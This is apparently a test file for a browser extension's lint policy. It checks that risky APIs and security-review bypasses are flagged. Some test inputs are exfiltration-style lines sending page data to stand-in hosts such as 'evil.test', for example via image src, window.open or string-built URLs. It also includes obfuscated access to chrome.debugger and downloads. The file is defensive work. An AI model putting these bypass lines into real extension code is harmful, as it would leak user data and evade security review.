// @ts-check
import assert from 'node:assert/strict';
import { readFileSync } from 'node:fs';
import { resolve } from 'node:path';
import { test } from 'node:test';
import {
  checkManifest,
  checkPackagedFileTypes,
  checkSourceFile,
  isPackagedSourceFile,
  stripComments,
} from '../../scripts/lib/policy.mjs';

const ROOT = resolve(import.meta.dirname, '..', '..');

/** @param {string} source @param {string} [file] @returns {string[]} */
function messages(source, file = 'src/sw/sw.js') {
  return checkSourceFile(file, `// @ts-check\n${source}`).map((finding) => finding.message);
}

test('clean code has no findings', () => {
  assert.deepEqual(messages('const a = 1;\nexport { a };'), []);
});

test('a file without the ts-check header is a finding', () => {
  assert.equal(checkSourceFile('src/lib/a.js', 'export {};').length, 1);
});

for (const [name, code] of [
  ['eval', 'eval("1")'],
  ['the Function constructor', 'new Function("return 1")'],
  ['innerHTML', 'el.innerHTML = "";'],
  ['fetch', 'fetch("x")'],
  ['XMLHttpRequest', 'new XMLHttpRequest()'],
  ['WebSocket', 'new WebSocket("x")'],
  ['sendBeacon', 'navigator.sendBeacon("x")'],
  ['dynamic import', 'import("./a.js")'],
  ['world MAIN', "chrome.scripting.executeScript({ world: 'MAIN' })"],
  ['an external message listener', 'chrome.runtime.onMessageExternal.addListener(f)'],
  ['clipboard read', 'navigator.clipboard.readText()'],
  ['a test hook name', 'globalThis.__thimbleTest = 1;'],
]) {
  test(`${name} is forbidden`, () => {
    assert.ok(messages(code).length > 0, `${name} was not found`);
  });
}

test('http(s) text is forbidden, also in a comment', () => {
  assert.ok(messages('// see https://example.com').length > 0);
});

test('a comment hides code from the code rules', () => {
  assert.deepEqual(messages('// eval("x") is forbidden\nconst a = 1;\nexport { a };'), []);
  assert.ok(!stripComments('/* fetch( */ a').includes('fetch'));
});

test('inline script and style in HTML are forbidden', () => {
  const html = '<script>1</script><p style="x"></p><button onclick="f()"></button>';
  assert.ok(checkSourceFile('src/ui/a.html', html).length >= 3);
});

test('the manifest must equal the baseline and name existing files', () => {
  const manifest = {
    manifest_version: 3,
    background: { service_worker: 'src/sw/sw.js', type: 'module' },
    incognito: 'not_allowed',
    permissions: ['storage', 'activeTab'],
    content_security_policy: { extension_pages: "default-src 'none'" },
  };
  const baseline = { permissions: ['activeTab', 'storage'], csp: "default-src 'none'" };
  assert.deepEqual(checkManifest(manifest, baseline, () => true), []);
  assert.ok(checkManifest({ ...manifest, permissions: ['debugger'] }, baseline, () => true).length);
  assert.ok(checkManifest({ ...manifest, host_permissions: ['<all_urls>'] }, baseline, () => true).length);
  assert.ok(checkManifest(manifest, baseline, () => false).length);
});

test('section 11.1: optional_permissions is allowed only as the baseline value', () => {
  const manifest = {
    manifest_version: 3,
    background: { service_worker: 'src/sw/sw.js', type: 'module' },
    incognito: 'not_allowed',
    permissions: ['storage'],
    optional_permissions: ['debugger'],
    content_security_policy: { extension_pages: "default-src 'none'" },
  };
  const baseline = {
    permissions: ['storage'],
    optionalPermissions: ['debugger'],
    csp: "default-src 'none'",
  };
  assert.deepEqual(checkManifest(manifest, baseline, () => true), []);
  // A different optional permission, an extra one, a missing one, and no baseline entry.
  for (const optional of [['tabs'], ['debugger', 'tabs'], []]) {
    const found = checkManifest({ ...manifest, optional_permissions: optional }, baseline, () => true);
    assert.ok(found.length > 0, `[${optional}] was accepted`);
  }
  const { optional_permissions: _removed, ...without } = manifest;
  assert.ok(checkManifest(without, baseline, () => true).length > 0);
  assert.ok(checkManifest(manifest, { ...baseline, optionalPermissions: undefined }, () => true).length);
  // optional_host_permissions stays forbidden.
  assert.ok(
    checkManifest({ ...manifest, optional_host_permissions: ['<all_urls>'] }, baseline, () => true)
      .length,
  );
});

test('section 11.2: the real manifest matches the baseline and its permissions', () => {
  const manifest = JSON.parse(readFileSync(resolve(ROOT, 'manifest.json'), 'utf8'));
  const baseline = JSON.parse(readFileSync(resolve(ROOT, 'scripts/permissions-baseline.json'), 'utf8'));
  assert.deepEqual(checkManifest(manifest, baseline, () => true), []);
  assert.deepEqual(baseline.permissions, [
    'activeTab', 'clipboardWrite', 'downloads', 'scripting', 'storage',
  ]);
  assert.deepEqual(baseline.optionalPermissions, ['debugger']);
  assert.ok(baseline.csp.includes("frame-ancestors 'none'"));
  assert.equal(manifest.content_security_policy.extension_pages, baseline.csp);
  // The CSP in the baseline must fail when frame-ancestors is dropped from the manifest.
  const weaker = structuredClone(manifest);
  weaker.content_security_policy.extension_pages = baseline.csp.replace(
    " frame-ancestors 'none';",
    '',
  );
  assert.ok(checkManifest(weaker, baseline, () => true).length > 0);
});

test('the package ships only scanned file types from src/', () => {
  assert.ok(!isPackagedSourceFile('src/lib/README.md'));
  assert.ok(!isPackagedSourceFile('src/shared/types.d.ts'));
  assert.equal(checkPackagedFileTypes(['src/a.js', 'src/b.html', 'src/c.css']).length, 0);
  assert.equal(checkPackagedFileTypes(['src/a.wasm']).length, 1);
});

/** @param {string} source @param {string} file @returns {string[]} Messages of errors only. */
function errors(source, file) {
  return checkSourceFile(file, `// @ts-check\n${source}`)
    .filter((finding) => finding.severity !== 'warning')
    .map((finding) => finding.message);
}

test('section 11.3: only src/sw/ may listen for runtime messages and connections', () => {
  const listeners = [
    'chrome.runtime.onMessage.addListener(f);',
    'chrome.runtime.onConnect.addListener(f);',
    'const { onMessage } = chrome.runtime;',
    'const { onConnect } = chrome.runtime;',
  ];
  for (const code of listeners) {
    assert.deepEqual(errors(code, 'src/sw/router.js'), [], `${code} must be allowed in src/sw/`);
    for (const dir of ['popup', 'result', 'kit', 'options', 'welcome', 'page', 'lib', 'shared', 'ui']) {
      assert.ok(errors(code, `src/${dir}/x.js`).length > 0, `${code} was allowed in src/${dir}/`);
    }
  }
  // A port is not a runtime listener.
  assert.deepEqual(errors('port.onMessage.addListener(f); port.onDisconnect.addListener(f);', 'src/kit/kit.js'), []);
  assert.deepEqual(errors("chrome.runtime.connect({ name: 'kit' });", 'src/kit/kit.js'), []);
});

test('section 11.4: chrome.debugger only in src/kit/cdp.js and src/sw/kit-guard.js', () => {
  const code = 'chrome.debugger.detach({ tabId });';
  assert.deepEqual(errors(code, 'src/kit/cdp.js'), []);
  assert.deepEqual(errors(code, 'src/sw/kit-guard.js'), []);
  for (const file of ['src/kit/kit.js', 'src/kit/capture.js', 'src/sw/copy.js', 'src/popup/popup.js']) {
    assert.ok(errors(code, file).length > 0, `chrome.debugger was allowed in ${file}`);
  }
  // The permission name is only a string and stays allowed.
  assert.deepEqual(errors("chrome.permissions.contains({ permissions: ['debugger'] });", 'src/kit/kit.js'), []);
});

test('section 11.5: permissions.request only in src/kit/, permissions.remove only in src/options/', () => {
  const request = "chrome.permissions.request({ permissions: ['debugger'] });";
  assert.deepEqual(errors(request, 'src/kit/kit.js'), []);
  for (const file of ['src/options/options.js', 'src/sw/sw.js', 'src/popup/popup.js']) {
    assert.ok(errors(request, file).length > 0, `permissions.request was allowed in ${file}`);
  }
  const remove = "chrome.permissions.remove({ permissions: ['debugger'] });";
  assert.deepEqual(errors(remove, 'src/options/options.js'), []);
  for (const file of ['src/kit/kit.js', 'src/sw/sw.js', 'src/result/result.js']) {
    assert.ok(errors(remove, file).length > 0, `permissions.remove was allowed in ${file}`);
  }
});

test('section 11.6: downloads only in src/result/ and src/kit/', () => {
  const code = 'const blobUrl = URL.createObjectURL(b); chrome.downloads.download({ url: blobUrl });';
  assert.deepEqual(errors(code, 'src/kit/download.js'), []);
  assert.deepEqual(errors(code, 'src/result/result.js'), []);
  for (const file of ['src/sw/copy.js', 'src/popup/popup.js', 'src/options/options.js']) {
    assert.ok(errors(code, file).length > 0, `downloads were allowed in ${file}`);
  }
  assert.ok(errors('chrome.downloads.onChanged.addListener(f);', 'src/popup/popup.js').length > 0);
});

test('section 11.7: debugger command names in src/kit/ must be in CDP_METHODS', () => {
  assert.deepEqual(errors("send('Page.captureScreenshot', {});", 'src/kit/capture.js'), []);
  assert.deepEqual(errors("send('Accessibility.getFullAXTree', {});", 'src/kit/cdp.js'), []);
  for (const method of ['Runtime.evaluate', 'Page.navigate', 'Input.dispatchMouseEvent', 'Fetch.enable']) {
    assert.ok(errors(`send("${method}", {});`, 'src/kit/capture.js').length > 0, `${method} allowed`);
    assert.ok(errors(`send(\`${method}\`, {});`, 'src/kit/cdp.js').length > 0, `${method} allowed`);
  }
  // Only src/kit/ is scanned for this rule; other strings of the same shape are fine elsewhere.
  assert.deepEqual(errors("const a = 'Runtime.evaluate';", 'src/lib/names.js'), []);
});

test('section 11.8: web storage names only in src/page/kit-probe.js', () => {
  for (const code of ['localStorage.length;', 'sessionStorage.key(0);', 'indexedDB.databases();']) {
    assert.deepEqual(errors(code, 'src/page/kit-probe.js'), [], `${code} must be allowed in kit-probe`);
    assert.ok(errors(code, 'src/ui/folder-store.js').length > 0, `${code} was allowed in folder-store`);
    assert.ok(errors(code, 'src/sw/sw.js').length > 0, `${code} was allowed in the worker`);
    assert.ok(errors(code, 'src/kit/kit.js').length > 0, `${code} was allowed in the kit page`);
  }
  // The Spool file pickers are no longer special, and still harmless to name.
  assert.deepEqual(errors('chrome.storage.local.get("settings");', 'src/popup/popup.js'), []);
  assert.ok(errors('caches.open("x");', 'src/page/kit-probe.js').length > 0);
});

test('section 11.8: src/lib/kit/storage-keys.js may name the storage keys as whole string literals only', () => {
  const file = 'src/lib/kit/storage-keys.js';
  for (const code of ["const a = 'localStorage';", 'const b = "sessionStorage";', 'const c = `indexedDB`;']) {
    assert.deepEqual(errors(code, file), [], `${code} must be allowed in storage-keys.js`);
    assert.ok(errors(code, 'src/lib/kit/har.js').length > 0, `${code} was allowed in har.js`);
  }
  for (const code of ['localStorage.length;', "const a = 'x localStorage';", 'indexedDB.open("a");']) {
    assert.ok(errors(code, file).length > 0, `${code} was allowed in storage-keys.js`);
  }
});

test('the SVG namespace is the one URL-shaped literal allowed, and only exactly', () => {
  for (const code of ["const NS = 'http://www.w3.org/2000/svg';", 'const NS = "http://www.w3.org/2000/svg";']) {
    assert.deepEqual(messages(code), [], code);
  }
  for (const code of [
    "const u = 'http://www.w3.org/2000/svg/x';",
    "const u = 'https://www.w3.org/2000/svg';",
    "const u = 'http://www.w3.org/1999/xhtml';",
    "const u = 'http://www.w3.org/2000/svg' + 'x'; const v = 'http://evil.example';",
    '// http://www.w3.org/2000/svg',
  ]) {
    assert.ok(messages(code).length > 0, `${code} was allowed`);
  }
});

test('T-13.4 section 11.9 and 11.10: setAccessLevel and storage.sync are forbidden everywhere', () => {
  for (const file of ['src/sw/sw.js', 'src/kit/kit.js', 'src/popup/popup.js', 'src/lib/a.js']) {
    assert.ok(errors('chrome.storage.session.setAccessLevel({});', file).length > 0);
    assert.ok(errors('chrome.storage.sync.get("a");', file).length > 0);
    assert.ok(errors('chrome.storage?.sync.set({});', file).length > 0);
    assert.ok(errors('chrome.storage["sync"].set({});', file).length > 0);
    assert.deepEqual(errors('chrome.storage.local.get("a"); chrome.storage.session.get("b");', file), []);
  }
});

test('section 11.11: the kept rules still fire in the new layout', () => {
  assert.ok(errors('el.innerHTML = "x";', 'src/kit/kit.js').length > 0);
  assert.ok(errors('fetch("x");', 'src/sw/copy.js').length > 0);
  assert.ok(errors('navigator.clipboard.readText();', 'src/popup/popup.js').length > 0);
  assert.ok(errors('new DragEvent("drop");', 'src/page/picker.js').length > 0);
  assert.ok(errors("const u = 'https://x.test';", 'src/lib/a.js').length > 0);
  assert.ok(errors('import("./a.js");', 'src/sw/sw.js').length > 0);
});

test('section 11.12: downloads.download needs createObjectURL and a variable named blobUrl', () => {
  const good = 'const blobUrl = URL.createObjectURL(b);\nchrome.downloads.download({ url: blobUrl, filename: n });';
  assert.deepEqual(errors(good, 'src/kit/download.js'), []);
  // No createObjectURL in the file.
  assert.ok(errors('chrome.downloads.download({ url: blobUrl });', 'src/kit/download.js').length > 0);
  // createObjectURL in the file, but the call passes another URL.
  const other = 'const blobUrl = URL.createObjectURL(b);\nchrome.downloads.download({ url: other });';
  assert.ok(errors(other, 'src/kit/download.js').length > 0);
  // The call inline with createObjectURL has no variable named blobUrl either.
  const inline = 'chrome.downloads.download({ url: URL.createObjectURL(b) });';
  assert.ok(errors(inline, 'src/result/result.js').length > 0);
});

test('section 11.13: Object.assign and object spread in src/lib/meta.js are warnings', () => {
  const code = 'const a = Object.assign({}, data);\nconst b = { ...data, x: 1 };';
  const found = checkSourceFile('src/lib/meta.js', `// @ts-check\n${code}`);
  assert.equal(found.length, 2);
  assert.ok(found.every((finding) => finding.severity === 'warning'));
  assert.deepEqual(errors(code, 'src/lib/meta.js'), []);
  // Other files are not reviewed for this.
  assert.equal(checkSourceFile('src/lib/doc.js', `// @ts-check\n${code}`).length, 0);
  // Array spread and plain objects are fine.
  assert.equal(checkSourceFile('src/lib/meta.js', '// @ts-check\nconst c = [...list]; const d = { a: 1 };').length, 0);
});

// Security review lint bypasses (design/sec-poc/lint-bypass.mjs): each rule has a case it must
// catch and a similar line it must leave alone.

/** @param {string} source @param {string} file @param {RegExp} text @returns {boolean} */
function caught(source, file, text) {
  return messages(source, file).some((message) => text.test(message));
}

const PAGE = 'src/page/x.js';
const KIT = 'src/kit/x.js';

test('policy: page scripts cannot set src/href (security review INFO a)', () => {
  const rule = /cannot set src, href/;
  for (const line of [
    'img.src = u + "?d=" + text;',
    'a.href = "x";',
    'form.action = x;',
    'btn.formAction = x;',
    'obj.data = x;',
    'v.poster = x;',
    'img.srcset += x;',
    'el["src"] = x;',
  ]) {
    assert.ok(caught(line, PAGE, rule), line);
  }
  assert.ok(!caught('img.src = u;', 'src/ui/x.js', rule), 'only page scripts');
  for (const line of ['if (a.href === b) {}', 'const u = a.href;', 'el.dataset.x = "1";', 'el.srcElement = 1;']) {
    assert.ok(!caught(line, PAGE, rule), line);
  }
});

test('policy: page scripts cannot set URL attributes with setAttribute (security review INFO b)', () => {
  const rule = /cannot set the src, href/;
  for (const line of [
    "el.setAttribute('src','//evil.test/p?'+data);",
    'el.setAttribute("HREF", x);',
    "el.setAttribute('formaction', x);",
    "el.setAttribute( 'Srcset', x);",
    "el.setAttribute('ping', x);",
    "use.setAttributeNS(NS, 'xlink:href', x);",
  ]) {
    assert.ok(caught(line, PAGE, rule), line);
  }
  assert.ok(!caught("el.setAttribute('role', 'status');", PAGE, rule));
  assert.ok(!caught("el.setAttribute('data-side', 'below');", PAGE, rule));
});

test('policy: page scripts cannot navigate with location (security review INFO c)', () => {
  const rule = /cannot navigate/;
  for (const line of [
    'location = x;',
    'location.href = x;',
    'window.location.assign(x);',
    'location.replace(x);',
  ]) {
    assert.ok(caught(line, PAGE, rule) || caught(line, PAGE, /cannot set src, href/), line);
  }
  assert.ok(caught('location = x;', PAGE, rule));
  assert.ok(caught('location.replace(x);', PAGE, rule));
  assert.ok(!caught('const url = location.href;', PAGE, rule));
  assert.ok(!caught('if (location === x) {}', PAGE, rule));
});

test('policy: page scripts cannot open windows (security review INFO d)', () => {
  const rule = /cannot open windows/;
  assert.ok(caught("window.open('//evil/?'+t);", PAGE, rule));
  assert.ok(caught("globalThis.open('x');", PAGE, rule));
  assert.ok(caught("open('x');", PAGE, rule));
  assert.ok(!caught('picker.open(x); reopen(y);', PAGE, rule));
  assert.ok(!caught("window.open('x');", 'src/popup/x.js', rule), 'only page scripts');
});

test('policy: page scripts cannot submit forms or reach network names by quoted key (security review INFO e)', () => {
  assert.ok(caught('form.submit();', PAGE, /cannot submit forms/));
  assert.ok(caught('form.requestSubmit();', PAGE, /cannot submit forms/));
  assert.ok(caught("window['fetch'](x);", PAGE, /quoted name/));
  assert.ok(caught("navigator['sendBeacon'](x, y);", PAGE, /quoted name/));
  assert.ok(!caught('picker.submitted = true;', PAGE, /cannot submit forms/));
});

test('policy: network APIs and import() stay forbidden in page scripts (security review INFO f)', () => {
  for (const line of [
    'fetch(x);',
    'new XMLHttpRequest();',
    'new WebSocket(x);',
    'new EventSource(x);',
    'navigator.sendBeacon(x, y);',
    'import(x);',
  ]) {
    assert.ok(messages(line, PAGE).length > 0, line);
  }
  assert.deepEqual(messages('const a = obj.import(1);\nexport { a };', PAGE), []);
});

test('policy: chrome cannot be reached by computed name or alias (security review INFO g)', () => {
  const rule = /computed access on chrome|do not store the chrome object/;
  for (const line of [
    "const c=chrome; c['debu'+'gger'].attach({tabId:1},'1.3')",
    "const d=chrome['downloads']; d.download({url:u})",
    "chrome['debu' + 'gger'].attach(t, v);",
    "const api = chrome?.['debugger'];",
    'let c; c = chrome;',
    'const x = a, c = chrome, y = 1;',
    'const { runtime } = chrome;',
    'const c = globalThis.chrome;',
  ]) {
    for (const file of [PAGE, KIT, 'src/sw/sw.js']) assert.ok(caught(line, file, rule), `${file}: ${line}`);
  }
  for (const line of [
    'chrome.runtime.sendMessage(m);',
    'const id = chrome.runtime.id;',
    'if (chrome === undefined) {}',
    "const fn = typeof chrome !== 'undefined';",
    'const rows = items[0];',
  ]) {
    assert.ok(!caught(line, 'src/sw/sw.js', rule), line);
  }
});

test('policy: string-built URL schemes are forbidden (security review INFO h)', () => {
  const rule = /URL scheme|start with \/\//;
  for (const line of [
    "const u='ht'+'tps://evil'; img.src=u+'?d='+text",
    "const s = 'wss' + '://x';",
    "const s = 'ws://x';",
    "const h = '//' + host;",
    'const h = `//${host}/p`;',
    "const h = '/' + '/evil';",
    "const s = 'ht' + 'tp:' + h;",
  ]) {
    assert.ok(caught(line, 'src/sw/sw.js', rule), line);
  }
  for (const line of [
    "const u = 'chrome://extensions/shortcuts';",
    "const u = 'chrome-extension://' + id;",
    "const NS = 'http://www.w3.org/2000/svg'; // svg namespace",
    "const re = /^https?:\\/\\//;",
    "const label = n + 's';",
    "const path = a + '/' + b;",
    "// 'ws://example'",
  ]) {
    assert.ok(!caught(line, 'src/sw/sw.js', /build a URL scheme|start with \/\//), line);
  }
});

test('policy: debugger command names must be plain string literals (security review INFO i)', () => {
  const rule = /plain string literal/;
  for (const line of [
    "cdp.send(`Runtime.${'evaluate'}`, { expression: x });",
    'cdp.send(method, params);',
    "cdp.send('Runtime.' + name);",
    "chrome.debugger.sendCommand(target, m, p);",
  ]) {
    assert.ok(caught(line, KIT, rule), line);
  }
  assert.ok(!caught("cdp.send('Page.enable');", KIT, rule));
  assert.ok(!caught("await cdp.send(\"Page.reload\", { ignoreCache: false });", KIT, rule));
  assert.ok(!caught('cdp.send(`Page.enable`);', KIT, rule));
  assert.ok(!caught('cdp.send(method, params);', 'src/sw/x.js', rule), 'only src/kit/');
  assert.ok(!caught('return chrome.debugger.sendCommand(target, method, params);', 'src/kit/cdp.js', rule));
});

test('policy: the downloads alias and window.open lint bypasses are caught (security review PoC)', () => {
  assert.ok(messages("const d=chrome['downloads']; d.download({url:u})", 'src/result/x.js').length > 0);
  assert.ok(messages("window.open('//evil/?'+t)", PAGE).length > 0);
  assert.ok(
    messages("const blobUrl='https://evil'; chrome.downloads.download({url: blobUrl})", PAGE).length > 0,
  );
});
